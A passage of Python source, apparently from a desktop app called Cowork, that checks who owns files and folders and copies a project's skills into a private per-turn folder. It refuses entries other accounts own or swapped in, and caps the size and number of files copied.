    gives no such number on every disk, so there the opened file's own
    owner must be one the check accepts (_windows_opened_file_is_the_users).
    """
    if judged is None:
        return False
    if os.name == "nt":
        return _windows_opened_file_is_the_users(fd, path, strict=strict)
    opened = os.fstat(fd)
    return os.path.samestat(opened, judged) and opened.st_uid == judged.st_uid


def _windows_opened_file_is_the_users(fd: int, path: Path, *, strict: bool = False) -> bool:
    """Whether the Windows file open as ``fd`` at ``path`` has an owner the check accepts, read from its own handle.

    The owner must be the user, Administrators or SYSTEM
    (owner_sid_is_accepted). A disk with no access lists records no owner,
    and neither does a share whose probe file reports a foreign owner too
    (_share_records_no_owner), so any file there passes, as
    _windows_file_is_the_users takes one. False when Windows won't show an
    owner, unless a caller needs errors distinguished from a foreign owner.
    """
    import msvcrt

    import ntsecuritycon
    import pywintypes

    if not _volume_keeps_acls(path, strict=strict):
        return True
    try:
        user_sid = _windows_user_sid(relative=path.name)
        if owner_sid_is_accepted(_handle_owner_sid(msvcrt.get_osfhandle(fd)), user_sid=user_sid):
            return True
        held = _open_held_windows_directory(path.parent, access=ntsecuritycon.FILE_READ_ATTRIBUTES)
    except (OSError, pywintypes.error) as exc:
        if strict:
            raise OSError(str(exc)) from exc
        return False
    try:
        return _share_records_no_owner(path.parent, held=held, user_sid=user_sid, strict=strict)
    finally:
        held.Close()


def _warn_settings_file_left_out_once(path: Path, reason: str, message: str) -> None:
    """Log ``message``, which names ``path`` as its one argument, with ``reason``, once per process for that file and reason."""
    if (str(path), reason) in _SETTINGS_FILES_WARNED:
        return
    _SETTINGS_FILES_WARNED.add((str(path), reason))
    logger.warning(message, shown_from_home(path), extra={"event": "settings_file_left_out", "reason": reason})


def shown_from_home(path: Path) -> str:
    """``path`` as a log line or a refusal names it: from ``~`` when it is in the home folder, ``~`` for the home folder itself, else in full."""
    try:
        relative = path.relative_to(Path.home()).as_posix()
    except ValueError:
        return str(path)
    return "~" if relative == "." else f"~/{relative}"


class EntryNotTheUsers(NamedTuple):
    """An entry in a folder the user had before the upgrade that isn't the user's own (first_entry_not_the_users)."""

    path: Path
    # True when this account may not read the entry, or list the folder
    # that holds it, so its owner can't be checked.
    unreadable: bool

    def refusal(self) -> PrivateFolderRefused:
        """The refusal that names the entry from ``~`` and says what to do."""
        shown = shown_from_home(self.path)
        if self.unreadable:
            return PrivateFolderRefused(
                f"Cowork can't read {shown} to check it, so it may belong to another account on this "
                "computer. Give your account read access to it, or remove it, and try again.",
                reason="unreadable",
            )
        return PrivateFolderRefused(
            f"{shown} belongs to another account on this computer, so Cowork won't use it. Remove it, "
            "or ask an administrator to, and try again.",
            reason="another_account",
        )


def first_entry_not_the_users(top: Path, *, reject_links: bool = False) -> EntryNotTheUsers | None:
    """The first entry at or below the folder ``top`` that isn't the user's own, or None when every one is.

    For a folder in the home folder from before the upgrade whose files the
    server, or anton inside it, reads by name, such as the global memory
    tier or a skill. An older build left such folders open to other accounts
    where the umask allowed it. The desktop closes them before it starts the
    server (cowork's home pass), so no other account can add an entry now,
    but one it added then is still there. Each entry counts by its own owner,
    as is_the_users_file counts a file: a link is neither followed nor
    entered, and neither is a folder on another device. Where the filesystem
    records no owner (_records_no_owner, or on Windows a volume or share
    _windows_file_is_the_users finds records none), every entry counts as the
    user's. None, too, for a missing ``top``. On POSIX each folder is read by
    a descriptor, opened without following a link, relative to the folder
    above it.

    """
    try:
        with pinned_dir(top.parent) as parent:
            return _HomeWalk(reject_links=reject_links).first_below(parent, top)
    except FileNotFoundError:
        return None
    except PrivateFolderRefused:
        raise
    except PermissionError:
        return EntryNotTheUsers(top, unreadable=True)


class _HomeWalk:
    """Check ownership on one filesystem below the supplied root."""

    def __init__(self, *, reject_links: bool = False) -> None:
        """Start a walk that takes its filesystem's device from the first entry it checks, and takes that filesystem as one that records owners until an entry shows it doesn't."""
        self._reject_links = reject_links
        self._device: int | None = None
        self._owners_recorded = True

    def first_below(self, parent: PinnedDir, top: Path) -> EntryNotTheUsers | None:
        """The first entry at or below ``top``, the entry ``top.name`` in ``parent``, that isn't the user's."""
        found, enter = self._check(parent, top.name, top)
        if found is not None or not enter:
            return found
        opened: list[tuple[PinnedDir, Path, list[str]]] = []
        try:
            listed = self._enter(parent, top.name, top)
            if isinstance(listed, EntryNotTheUsers):
                return listed
            if listed is not None:
                opened.append(listed)
            while opened:
                folder, path, names = opened[-1]
                if not names:
                    opened.pop()
                    folder.close()
                    continue
                name = names.pop()
                found, enter = self._check(folder, name, path / name)
                if found is None and enter:
                    listed = self._enter(folder, name, path / name)
                    if isinstance(listed, EntryNotTheUsers):
                        found = listed
                    elif listed is not None:
                        opened.append(listed)
                if found is not None:
                    return found
        finally:
            for folder, _path, _names in opened:
                folder.close()
        return None

    def _check(self, folder: PinnedDir, name: str, path: Path) -> tuple[EntryNotTheUsers | None, bool]:
        """The entry ``name`` in ``folder`` when it isn't the user's, and whether to enter it."""
        try:
            seen = dir_lstat(folder, name)
        except FileNotFoundError:
            return None, False
        except PermissionError:
            return EntryNotTheUsers(path, unreadable=True), False
        if self._device is None:
            self._device = seen.st_dev
        # Readers of in-place skills can follow entries the walk did not
        # enter. Leave those skills to the checked project copy.
        if self._reject_links and (_is_link(seen) or seen.st_dev != self._device):
            return EntryNotTheUsers(path, unreadable=True), False
        if self._owners_recorded and not _home_entry_is_the_users(path, seen=seen):
            if os.name == "nt" or not _records_no_owner(folder):
                return EntryNotTheUsers(path, unreadable=False), False
            # Every entry on this mount reports the same foreign owner.
            self._owners_recorded = False
        return None, stat.S_ISDIR(seen.st_mode) and not _is_link(seen) and seen.st_dev == self._device

    def _enter(
        self, folder: PinnedDir, name: str, path: Path
    ) -> tuple[PinnedDir, Path, list[str]] | EntryNotTheUsers | None:
        """The folder ``name`` in ``folder``, opened, with the names in it; None when it went."""
        try:
            child = open_pinned_child(folder, name)
        except FileNotFoundError:
            return None
        except PermissionError:
            return EntryNotTheUsers(path, unreadable=True)
        try:
            with dir_scandir(child) as entries:
                names = sorted((entry.name for entry in entries), reverse=True)
        except PermissionError:
            child.close()
            return EntryNotTheUsers(path, unreadable=True)
        except BaseException:
            child.close()
            raise
        return child, path, names


class SkillCopySkip(StrEnum):
    """Why a turn's copy of a project's skills (copy_project_skills) leaves an entry out; a log line's ``reason``.

    ANOTHER_ACCOUNT, UNREADABLE and CHANGED drop the whole skill that holds
    the entry: they are what an entry another account planted, or swapped in
    while the copy read it, looks like. Every other reason leaves out the
    entry alone, and the skill only when the entry is the skill's own folder
    or its SKILL.md, without which anton can't load it.
    """

    ANOTHER_ACCOUNT = "another_account"
    UNREADABLE = "unreadable"
    CHANGED = "changed"
    # A link to nothing, in a loop of links, or past the longest name the
    # system takes.
    LINK_TO_NOTHING = "link_to_nothing"
    # A link or folder that leads back into a folder the copy already holds.
    LOOP = "loop"
    # A link to a file or folder another account owns, or that leads
    # through a folder another account can write, or to root's or an
    # administrator's entry that its group or others can write, or to one
    # this account can't read or reach. It is neither followed nor copied.
    LINK_TARGET_NOT_THE_USERS = "link_target_not_the_users"
    # An entry root or an administrator owns in the user's own folders, as a
    # run with sudo can leave one, whatever its mode, or a link of theirs
    # with a second name. Root can already read the folder, so it isn't
    # another account's planted entry (_skill_entry_owner).
    ROOT_OWNED = "root_owned"
    # In a library a judged link leads to, root's or an administrator's
    # entry that its group or others can write. In a library, one with no
    # write bit that the user can read is copied (_skill_entry_owner).
    ROOTS_WRITABLE = "roots_writable"
    # In a library a judged link leads to, root's or an administrator's
    # entry that the user can't read, by its mode bits or by the kernel.
    ROOTS_UNREADABLE = "roots_unreadable"
    # A FIFO, a socket or a device.
    NOT_A_FILE_OR_FOLDER = "not_a_file_or_folder"
    # A skills/ that is a file, or a link to a file.
    NOT_A_FOLDER = "not_a_folder"
    # A folder another disk is mounted on.
    OTHER_DEVICE = "other_device"
    # A name the copy never copies (_left_out_by_name).
    EXCLUDED = "excluded"
    # A folder that holds a pyvenv.cfg of the user's, or of root's or an
    # administrator's that nobody else can write: a Python virtual
    # environment by any name (_VIRTUAL_ENVIRONMENT_MARKER).
    VIRTUAL_ENVIRONMENT = "virtual_environment"
    # A file over SKILL_COPY_FILE_MAX_BYTES.
    OVER_SIZE_CAP = "over_size_cap"
    # An entry past a skill's or the turn's total (_CopyBudget).
    OVER_TOTAL = "over_total"


#: Why a turn's copy leaves out alone, by its owner, an entry root or an
#: administrator owns (_skill_entry_owner). Any other owner's entry drops its
#: skill.
_ROOTS_ENTRY_LEFT_OUT_ALONE = frozenset(
    {SkillCopySkip.ROOT_OWNED, SkillCopySkip.ROOTS_WRITABLE, SkillCopySkip.ROOTS_UNREADABLE}
)


#: The most a turn's copy of a project's skills copies: of one file, of one
#: skill, and of all the project's skills in one turn (copy_project_skills).
#: Keep a separate allowance for top-level folders, SKILL.md and stats.json
#: so one large collection of tools cannot crowd out every later skill.
#: Together the two allowances bound all copies to 64 MB and 4,000 entries.
SKILL_COPY_FILE_MAX_BYTES = 512_000
SKILL_COPY_SKILL_MAX_BYTES = 4_000_000
SKILL_COPY_SKILL_MAX_ENTRIES = 500
SKILL_COPY_TURN_MAX_BYTES = 32_000_000
SKILL_COPY_TURN_MAX_ENTRIES = 2_000

SKILL_COPY_METADATA_MAX_BYTES = 32_000_000
SKILL_COPY_METADATA_MAX_ENTRIES = 2_000

#: The files of a skill's own folder that anton reads by name.
_SKILL_FILES_ANTON_READS = frozenset({SKILL_FILE, "stats.json"})

#: Names a turn's copy never copies, besides every hidden name such as .git,
#: .venv or .DS_Store: caches and package folders anton doesn't read.
_NAMES_LEFT_OUT_OF_THE_COPY = frozenset({"__pycache__", "node_modules"})

#: The file that makes a folder a Python virtual environment, by any name.
_VIRTUAL_ENVIRONMENT_MARKER = "pyvenv.cfg"


def _left_out_by_name(name: str) -> bool:
    """Whether a turn's copy of a project's skills leaves out an entry named ``name`` without looking at it."""
    return name.startswith(".") or name in _NAMES_LEFT_OUT_OF_THE_COPY


@dataclass
class _CopyBudget:
    """The bytes and the entries, files and folders, a copy may still make."""

    bytes_left: int
    entries_left: int

    def fits(self, size: int) -> bool:
        """Whether one more entry of ``size`` bytes fits."""
        return size <= self.bytes_left and self.entries_left > 0

    def spend(self, size: int) -> None:
        """Count one more entry of ``size`` bytes."""
        self.bytes_left -= size
        self.entries_left -= 1

    def close(self) -> None:
        """Let nothing more in, once an entry didn't fit.

        The copy reads each folder in name order, files first, so a cap
        always cuts the same entries.
        """
        self.bytes_left = self.entries_left = 0


class SkippedSkillEntry(NamedTuple):
    """An entry a turn's copy of a project's skills left out, and why."""

    path: Path
    reason: SkillCopySkip


class SkillCopyOutcome(NamedTuple):
    """What a turn's copy made of one entry at the top of a project's skills/ (copy_project_skills)."""

    # The entry at the top of skills/, by its path in the project.
    skill: Path
    # Why the turn has no copy of the skill, naming the entry at or below it
    # that left it out; None when the turn has one.
    left_out: SkippedSkillEntry | None
    # The entries left out, each alone, of a skill the turn has.
    skipped: tuple[SkippedSkillEntry, ...]
    # The store's folder the entry links to, which the turn reads in place of
    # a copy (copy_project_skills' ``store_skills``); None for a copy.
    in_store: Path | None = None


class _OwnersOnTheProjectsDisk:
    """Whether the disk that holds a project records each entry's owner, asked of the project's .anton alone.

    A filesystem that records no owner, such as a VirtualBox shared folder or
    a share mounted without the user's uid, reports one foreign owner for
    every entry, and only a file made there tells that apart from an entry
    another account owns (_records_no_owner, and on Windows the share probe
    of _windows_file_is_the_users). A turn's copy of the project's skills
    makes no file in the folders it reads, which are the user's own, so it
    asks, once and only when an entry reports a foreign owner, the turn's own
    check of the project's .anton (_private_child), whose probe, if any,
    lands in .anton. An entry on that disk then counts by the answer. An
    entry on any other disk, such as a skills/ that links elsewhere, counts
    by the owner it reports.
    """

    def __init__(self, project: Path) -> None:
        """Keep ``project``, whose .anton is asked about its disk at the first entry that reports a foreign owner (recorded); nothing is asked yet."""
        self._project = project
        # The .anton's disk, and whether it records owners; None until asked.
        self._answer: tuple[int | None, bool] | None = None

    def recorded(self, device: int) -> bool:
        """Whether an entry on the disk ``device`` reports its real owner."""
        if self._answer is None:
            self._answer = self._ask_the_projects_anton()
        anton_device, recorded = self._answer
        return recorded or device != anton_device

    def _ask_the_projects_anton(self) -> tuple[int | None, bool]:
        """The disk of the project's .anton and whether it records owners; owners count as recorded without one.

        Owners count as recorded, too, when the project or its .anton is
        refused, or when Windows fails in a way pywin32 raises as its own
        error, which is no OSError, such as a sharing violation while
        another process holds .anton: an entry that reports a foreign owner
        then counts as another account's, and its skill is left out, rather
        than the error failing the turn.
        """
        try:
            with (
                pinned_project(self._project) as project,
                _private_child(project, ".anton", relative=".anton", create=False) as anton,
            ):
                folder = anton.folder
                seen = os.fstat(folder.fd) if folder.fd is not None else os.stat(folder.path)
                return seen.st_dev, anton.owners_kept
        except (FileNotFoundError, PrivateFolderRefused):
            return None, True
        except _windows_api_errors():
            return None, True


def _windows_api_errors() -> tuple[type[Exception], ...]:
    """pywin32's error class on Windows, which is no OSError, for an ``except`` clause; nothing elsewhere."""
    if os.name != "nt":
        return ()
    import pywintypes

    return (pywintypes.error,)


class _SkillCopy:
    """One skill's copy: its total and the turn's, the owners on the project's disk, the entries it left out alone, and the one among them that leaves out the whole skill."""

    def __init__(self, *, turn: _CopyBudget, metadata: _CopyBudget, owners: _OwnersOnTheProjectsDisk) -> None:
        """Start one skill's copy inside the turn's budget ``turn``, with a skill's own limits, judging a foreign owner by ``owners``, and nothing left out yet."""
        self.turn = turn
        self.metadata = metadata
        self.created_root = False
        self.owners = owners
        self.budget = _CopyBudget(bytes_left=SKILL_COPY_SKILL_MAX_BYTES, entries_left=SKILL_COPY_SKILL_MAX_ENTRIES)
        self.skipped: list[SkippedSkillEntry] = []
        self.left_out: SkippedSkillEntry | None = None

    def take_metadata(self, size: int) -> bool:
        """Reserve a top-level folder or metadata file in the turn's shared allowance."""
        if not self.metadata.fits(size):
            return False
        self.metadata.spend(size)
        return True

    def take(self, size: int) -> bool:
        """Whether one more entry of ``size`` bytes fits both the skill's total and the turn's, counting it when it does.

        A total it doesn't fit takes nothing more (_CopyBudget.close).
        """
        fits = True
        for budget in (self.budget, self.turn):
            if not budget.fits(size):
                budget.close()
                fits = False
        if fits:
            self.budget.spend(size)
            self.turn.spend(size)
        return fits

    def skip(self, path: Path, reason: SkillCopySkip, *, depth: int, name: str) -> None:
        """Leave out the entry at ``path`` alone, whose name in the copy is ``name``, ``depth`` folders below the skill's own.

        When the entry is the skill's own folder (depth 0) or its SKILL.md,
        the whole skill is left out with it.
        """
        skipped = SkippedSkillEntry(path, reason)
        self.skipped.append(skipped)
        if self.left_out is None and (depth == 0 or (depth == 1 and name == SKILL_FILE)):
            self.left_out = skipped


def copy_project_skills(
    source: Path, destination: Path, *, store_skills: Collection[Path] = ()
) -> list[SkillCopyOutcome]:
    """Copy the user's own skills in the project's ``source`` folder into ``destination``, a fresh private folder.

    For a desktop project outside the Cowork home (checks_project_skills): the
    project keeps its permissions, and anton reads this turn's copy. Each
    entry is read by a descriptor and copied only when it is the user's own,
    with owner-only modes in the copy. A skill that holds an entry another
    account owns, an entry the user can't read, or one that changed while it
    was read is left out whole. An entry that is only of no use, such as a
    link to nothing, a FIFO, or an entry root owns in the user's own folders,
    as a run with sudo can leave one, is left out alone (SkillCopySkip). So
    are hidden names such as .git, caches, package folders and virtual
    environments, and whatever is past the copy's limits
    (SKILL_COPY_FILE_MAX_BYTES and the totals beside it): a turn copies each
    folder in name order, its files first, so the limits always cut the
    same entries. A skill left out whole counts toward none of the turn's
    totals. A link to root's program that the user can read and no other
    account can change, such as a skill's ``tools/env`` link to
    ``/usr/bin/env``, is followed and copied when it is under those limits
    (_skill_link_leads_to). Returns one
    outcome per entry at the top of ``source``.

    ``source`` may be a link the user owns to a folder the user owns, such as
    a skills library the user keeps elsewhere, or to a folder root or an
    administrator owns, such as a library an administrator installed under
    /opt, that no other account can change: the copy reads that folder
    (_enter_skills_root), and changes no mode there either. In such a
    library, root's or an administrator's entry with no group or other write
    bit that the user can read is copied as the user's own, in a folder of
    theirs that no other account can write (_skill_entry_owner), and one
    with such a write bit, or one the user can't read, is left out alone
    (ROOTS_WRITABLE, ROOTS_UNREADABLE). In the user's own folders, root's
    entry is left out alone, whatever its mode (ROOT_OWNED).
    Anything else at ``source`` leaves out every skill, with one outcome
    that says why.

    The copy makes no file where it reads, not even a probe of who owns what:
    where an entry reports a foreign owner, it asks the project's .anton
    whether the disk records owners (_OwnersOnTheProjectsDisk).

    ``store_skills`` are the folders of the user's own skills in the Cowork
    home's store that the caller has checked (artifact_skill_dirs), as the
    desktop's fan-out links them into each project (reconcile_project). An
    entry at the top of ``source`` that is a link of the user's to one of
    them is not copied: its outcome names that folder (``in_store``), for
    the caller to link from ``destination``. The turn then reads the skill in
    the store, which the desktop keeps private, so an artifact build still
    follows it (anton's skills_artifact_roots) and its stats.json updates
    stay with it.
    """
    outcomes: list[SkillCopyOutcome] = []
    turn = _CopyBudget(bytes_left=SKILL_COPY_TURN_MAX_BYTES, entries_left=SKILL_COPY_TURN_MAX_ENTRIES)
    metadata = _CopyBudget(bytes_left=SKILL_COPY_METADATA_MAX_BYTES, entries_left=SKILL_COPY_METADATA_MAX_ENTRIES)
    owners = _OwnersOnTheProjectsDisk(source.parent)
    with ExitStack() as held:
        scratch = held.enter_context(pinned_dir(destination.parent))
        # A turn only publishes a fresh snapshot. Refuse a stale destination
        # before an earlier turn's unchecked entries can become visible.
        dir_mkdir(scratch, destination.name, mode=0o700)
        private = held.enter_context(_private_child(scratch, destination.name, relative=destination.name, create=False))
        protected = _volume_keeps_acls(destination, strict=True) if os.name == "nt" else private.modes_kept
        if not private.owners_kept or not protected:
            raise PrivateFolderRefused("Cowork could not make its turn skills private.", reason="permissions_not_changed")
        copy_folder = os.fstat(private.folder.fd) if private.folder.fd is not None else os.stat(destination)
        try:
            root = _enter_skills_root(held, source, owners=owners)
            if isinstance(root, _SkillsRoot):
                with dir_scandir(root.folder) as entries:
                    names = sorted(entry.name for entry in entries)
        except FileNotFoundError:
            return []
        except PrivateFolderRefused as refused:
            reason = SkillCopySkip.ANOTHER_ACCOUNT if refused.reason == "another_account" else SkillCopySkip.UNREADABLE
            root = SkippedSkillEntry(source, reason)
        except (OSError, *_windows_api_errors()):
            root = SkippedSkillEntry(source, SkillCopySkip.UNREADABLE)
        if root is None:
            return []
        if isinstance(root, SkippedSkillEntry):
            return [SkillCopyOutcome(source, root, ())]
        # Neither the folder the copy reads nor the copy itself is entered
        # again, so a link below skills/ back to either, or a skills/ that
        # links to a folder above the copy, stops there.
        never_again = {*root.seen, (copy_folder.st_dev, copy_folder.st_ino)}
        in_the_store = _the_stores_skills(store_skills)
        for name in names:
            in_store = _links_to_the_store(root.folder, name, in_the_store, owners=owners)
            if in_store is not None:
                outcomes.append(SkillCopyOutcome(source / name, None, (), in_store=in_store))
                continue
            local = destination / name
            copy = _SkillCopy(turn=turn, metadata=metadata, owners=owners)
            # A skill left out whole takes nothing of the turn's totals, so
            # what it copied before it was dropped is given back.
            turn_left = (turn.bytes_left, turn.entries_left)
            metadata_left = (metadata.bytes_left, metadata.entries_left)
            left_out = (
                _copy_skill_entry(
                    root.folder,
                    name,
                    local,
                    copy=copy,
                    ancestors=set(never_again),
                    depth=0,
                    in_a_library=root.in_a_library,
                )
                or copy.left_out
            )
            if left_out is not None:
                turn.bytes_left, turn.entries_left = turn_left
                metadata.bytes_left, metadata.entries_left = metadata_left
                # A name collision on the destination filesystem can mean a
                # previous skill already owns this spelling of the path.
                if copy.created_root:
                    if local.is_dir() and not local.is_symlink():
                        shutil.rmtree(local)
                    else:
                        local.unlink(missing_ok=True)
            outcomes.append(SkillCopyOutcome(source / name, left_out, () if left_out else tuple(copy.skipped)))
    return outcomes


def _the_stores_skills(store_skills: Collection[Path]) -> dict[tuple[int, int], Path]:
    """The store's skill folders by identity, (device, inode), each as a stat finds it now; one that is gone is left out."""
    found: dict[tuple[int, int], Path] = {}
    for folder in store_skills:
        try:
            seen = os.stat(folder)
        except OSError:
            continue
        if stat.S_ISDIR(seen.st_mode) and seen.st_ino:
            found[(seen.st_dev, seen.st_ino)] = folder
    return found


def _links_to_the_store(
    folder: PinnedDir, name: str, in_the_store: dict[tuple[int, int], Path], *, owners: _OwnersOnTheProjectsDisk
) -> Path | None:
    """The store's folder that the entry ``name`` in ``folder`` links to, when it is a link of the user's to one; else None.

    The entry is then read no further: the caller links the store's folder
    itself, so a link swapped after this check changes nothing the turn
    reads. Anything else, an error included, is left to the copy, which
    reads it as any other entry.
    """
    if not in_the_store:
        return None
    path = folder.path / name
    try:
        seen = dir_lstat(folder, name)
        if not _is_link(seen) or _skill_entry_owner(path, seen=seen, owners=owners, in_a_library=False) is not None:
            return None
        target = dir_stat(folder, name, follow_symlinks=True)
    except (OSError, *_windows_api_errors()):
        return None
    return in_the_store.get((target.st_dev, target.st_ino))


class _SkillsRoot(NamedTuple):
    """The folder a turn's copy of a project's skills reads (_enter_skills_root)."""

    folder: PinnedDir
    # The identities, (device, inode), the copy never enters again: the
    # folder, and the link to it when the project's skills/ is one.
    seen: frozenset[tuple[int, int]]
    # Whether the folder is root's or an administrator's library that a link
    # the copy judged led to (_skill_link_leads_to), whose root or
    # administrator entries count (_skill_entry_owner).
    in_a_library: bool = False


def _enter_skills_root(
    held: ExitStack, source: Path, *, owners: _OwnersOnTheProjectsDisk
) -> _SkillsRoot | SkippedSkillEntry | None:
    """Open the folder at the project's ``source``, its skills/, for a turn's copy, held open in ``held``; None when it is missing.

    A regular file at ``source`` is NOT_A_FOLDER, and a FIFO, a socket or a
    device is NOT_A_FILE_OR_FOLDER, both by the lstat, before anything opens
    it. A real folder must be the user's, by the owner of the folder opened
    (_skill_entry_owner). The user's own link, by its own owner, is followed
    to a folder the user owns. A link that root or an administrator made,
    with one name, and the user's own link to a folder root or an
    administrator owns, such as a library installed under /opt, are judged
    by where they lead
    (_skill_link_leads_to): through no folder another account can write, to
    a folder of the user's or to root's or an administrator's with no group
    or other write bit that the user can read and search. The folder is then
    opened by its real path without following a link at its name, and kept
    only when it is the folder the link led to (os.path.samestat) and the
    link is still the one checked. So a link or a path swapped in between is
    left out as CHANGED, and the copy reads no other folder. Anything else
    comes back as the entry that leaves every skill out, and why. No refusal
    here warns on its own: the caller's one line names the reason. No mode
    changes, in the folder or on the way to it.
    """
    project = held.enter_context(pinned_dir(source.parent))
    try:
        seen = dir_lstat(project, source.name)
    except FileNotFoundError:
        return None
    if not _is_link(seen):
        if stat.S_ISREG(seen.st_mode):
            return SkippedSkillEntry(source, SkillCopySkip.NOT_A_FOLDER)
        if not stat.S_ISDIR(seen.st_mode):
            return SkippedSkillEntry(source, SkillCopySkip.NOT_A_FILE_OR_FOLDER)
        folder = _open_skills_folder(held, project, source)
        if folder is None:
            return SkippedSkillEntry(source, SkillCopySkip.CHANGED)
        identity = os.fstat(folder.fd) if folder.fd is not None else os.stat(source)
        if not os.path.samestat(seen, identity):
            return SkippedSkillEntry(source, SkillCopySkip.CHANGED)
        owner = _skill_entry_owner(source, seen=identity, owners=owners, in_a_library=False)
        if owner is not None:
            return SkippedSkillEntry(source, owner)
        return _SkillsRoot(folder, frozenset({(identity.st_dev, identity.st_ino)}))
    owner = _skill_entry_owner(source, seen=seen, owners=owners, in_a_library=False)
    if owner is not None and not (owner is SkillCopySkip.ROOT_OWNED and seen.st_nlink == 1):
        return SkippedSkillEntry(source, owner)
    try:
        target_seen = dir_stat(project, source.name, follow_symlinks=True)
    except FileNotFoundError:
        return SkippedSkillEntry(source, SkillCopySkip.LINK_TO_NOTHING)
    except PermissionError:
        return SkippedSkillEntry(source, SkillCopySkip.LINK_TARGET_NOT_THE_USERS)
    except OSError as exc:
        if exc.errno not in (errno.ELOOP, errno.ENOTDIR, errno.ENAMETOOLONG):
            raise
        return SkippedSkillEntry(source, SkillCopySkip.LINK_TO_NOTHING)
    if not stat.S_ISDIR(target_seen.st_mode):
        return SkippedSkillEntry(source, SkillCopySkip.NOT_A_FOLDER)
    judged = _judged_by_where_it_leads(seen, target_seen, owner=owner, owners=owners)
    if judged:
        verdict = _skill_link_leads_to(project, source.name, seen=seen, target_seen=target_seen)
        if verdict is not None:
            return SkippedSkillEntry(source, verdict)
    elif owner is not None:
        return SkippedSkillEntry(source, owner)
    target = Path(os.path.realpath(source))
    try:
        target_parent = held.enter_context(pinned_dir(target.parent))
        folder = _open_skills_folder(held, target_parent, target)
        if folder is None:
            return SkippedSkillEntry(source, SkillCopySkip.CHANGED)
        identity = os.fstat(folder.fd) if folder.fd is not None else os.stat(target)
        if not os.path.samestat(identity, target_seen) or not os.path.samestat(dir_lstat(project, source.name), seen):
            return SkippedSkillEntry(source, SkillCopySkip.CHANGED)
    except (FileNotFoundError, NotADirectoryError):
        # The link, or a folder on the way to its target, went or changed
        # since the stat through it.
        return SkippedSkillEntry(source, SkillCopySkip.CHANGED)
    if _skill_entry_owner(target, seen=identity, owners=owners, in_a_library=judged) is not None:
        return SkippedSkillEntry(source, SkillCopySkip.LINK_TARGET_NOT_THE_USERS)
    return _SkillsRoot(
        folder,
        frozenset({(identity.st_dev, identity.st_ino), (seen.st_dev, seen.st_ino)}),
        in_a_library=judged and identity.st_uid != os.geteuid(),
    )


def _open_skills_folder(held: ExitStack, parent: PinnedDir, path: Path) -> PinnedDir | None:
    """Open the folder ``path.name`` in ``parent``, held open in ``held``, never following a link at that name.

    On POSIX by a descriptor opened O_NOFOLLOW. On Windows, where a
    PinnedDir holds only a path, by a hold that stops a rename and refuses a
    link (_windows_directory), checking no owner of its own and warning of
    nothing. None when the name no longer holds a folder, or holds a link,
    as when one was swapped in since the caller's stat. Raises
    FileNotFoundError when nothing is there, and PermissionError when this
    account may not open the folder.
    """
    if os.name == "nt":
        return _hold_windows_skills_folder(held, path)
    try:
        return held.enter_context(closing(open_pinned_child(parent, path.name)))
    except OSError as exc:
        if exc.errno in (errno.ELOOP, errno.ENOTDIR):
            return None
        raise


def _hold_windows_skills_folder(held: ExitStack, path: Path) -> PinnedDir | None:
    """_open_skills_folder's Windows half: hold the folder at ``path`` in ``held`` (_windows_directory)."""
    import pywintypes
    import winerror

    try:
        hold = held.enter_context(_windows_directory(path, link_refusal=_folder_is_a_link(path)))
    except (PrivateFolderRefused, NotADirectoryError):
        return None
    except pywintypes.error as exc:
        if exc.winerror in (winerror.ERROR_FILE_NOT_FOUND, winerror.ERROR_PATH_NOT_FOUND):
            raise FileNotFoundError(errno.ENOENT, os.strerror(errno.ENOENT), str(path)) from exc
        if exc.winerror == winerror.ERROR_ACCESS_DENIED:
            raise PermissionError(errno.EACCES, os.strerror(errno.EACCES), str(path)) from exc
        raise
    return _HeldWindowsFolder(None, path, held=hold.handle)


def _copy_skill_entry(
    parent: PinnedDir,
    name: str,
    destination: Path,
    *,
    copy: _SkillCopy,
    ancestors: set[tuple[int, int]],
    depth: int,
    in_a_library: bool,
    link: Path | None = None,
    expected: os.stat_result | None = None,
) -> SkippedSkillEntry | None:
    """Copy the entry ``name`` in ``parent`` to ``destination``, ``depth`` folders below its skill's own folder.

    Returns the entry that drops the whole skill (ANOTHER_ACCOUNT, UNREADABLE
    or CHANGED), or None. An entry left out alone is recorded in ``copy``. A
    link the user owns is followed into a target the user owns, which is
    copied in its place; ``link`` is then the link's path and ``expected``
    what its stat found. A link root or an administrator made with one name,
    and the user's own link to an entry root or an administrator owns, are
    followed only when they lead, through no folder another account can
    write, to the user's entry or to root's or an administrator's with no
    group or other write bit that the user can read (_skill_link_leads_to).
    What such a link leads to is in a library (``in_a_library``), and so is
    each entry in a folder of root's or an administrator's below it, which
    no other account can write; an entry in a folder of the user's isn't,
    since a team may share it. Any other link is left out alone: one whose
    target another account owns, or that leads through such a folder or to
    root's entry with a write bit (LINK_TARGET_NOT_THE_USERS), and a link to
    nothing. Root's or an administrator's entry that isn't a link is copied
    in a library when it has no group or other write bit and the user can
    read it, and is left out alone when not (ROOTS_WRITABLE or
    ROOTS_UNREADABLE), and anywhere in the user's own folders (ROOT_OWNED;
    _skill_entry_owner). A name the copy never
    copies is left out before anything reads it, and so is a link in a
    skill whose target has such a name. A folder that holds a
    pyvenv.cfg is a Python virtual environment, left out alone
    (VIRTUAL_ENVIRONMENT), by the marker's owner (_skill_entry_owner):
    another account's marker drops the skill (ANOTHER_ACCOUNT), and root's
    marker that its group or others can write, or that the user can't read,
    makes no virtual environment. Root's marker counts wherever it is, since
    a marker only leaves a folder out.
    """
    path = parent.path / name
    if link is None and _left_out_by_name(destination.name):
        copy.skip(path, SkillCopySkip.EXCLUDED, depth=depth, name=destination.name)
        return None
    try:
        seen = dir_lstat(parent, name)
        if expected is not None and not _is_link(seen) and not os.path.samestat(seen, expected):
            return SkippedSkillEntry(path, SkillCopySkip.CHANGED)
        owner = _skill_entry_owner(path, seen=seen, owners=copy.owners, in_a_library=in_a_library)
        roots_link = owner is SkillCopySkip.ROOT_OWNED and _is_link(seen) and seen.st_nlink == 1
        if owner is not None and not roots_link:
            if link is not None:
                copy.skip(link, SkillCopySkip.LINK_TARGET_NOT_THE_USERS, depth=depth, name=destination.name)
                return None
            if owner in _ROOTS_ENTRY_LEFT_OUT_ALONE:
                copy.skip(path, owner, depth=depth, name=destination.name)
                return None
            return SkippedSkillEntry(path, owner)
        if _is_link(seen):
            link_id = (seen.st_dev, seen.st_ino)
            if not seen.st_ino:
                return SkippedSkillEntry(path, SkillCopySkip.UNREADABLE)
            if link_id in ancestors:
                copy.skip(path, SkillCopySkip.LOOP, depth=depth, name=destination.name)
                return None
            try:
                target_seen = dir_stat(parent, name, follow_symlinks=True)
            except FileNotFoundError:
                copy.skip(path, SkillCopySkip.LINK_TO_NOTHING, depth=depth, name=destination.name)
                return None
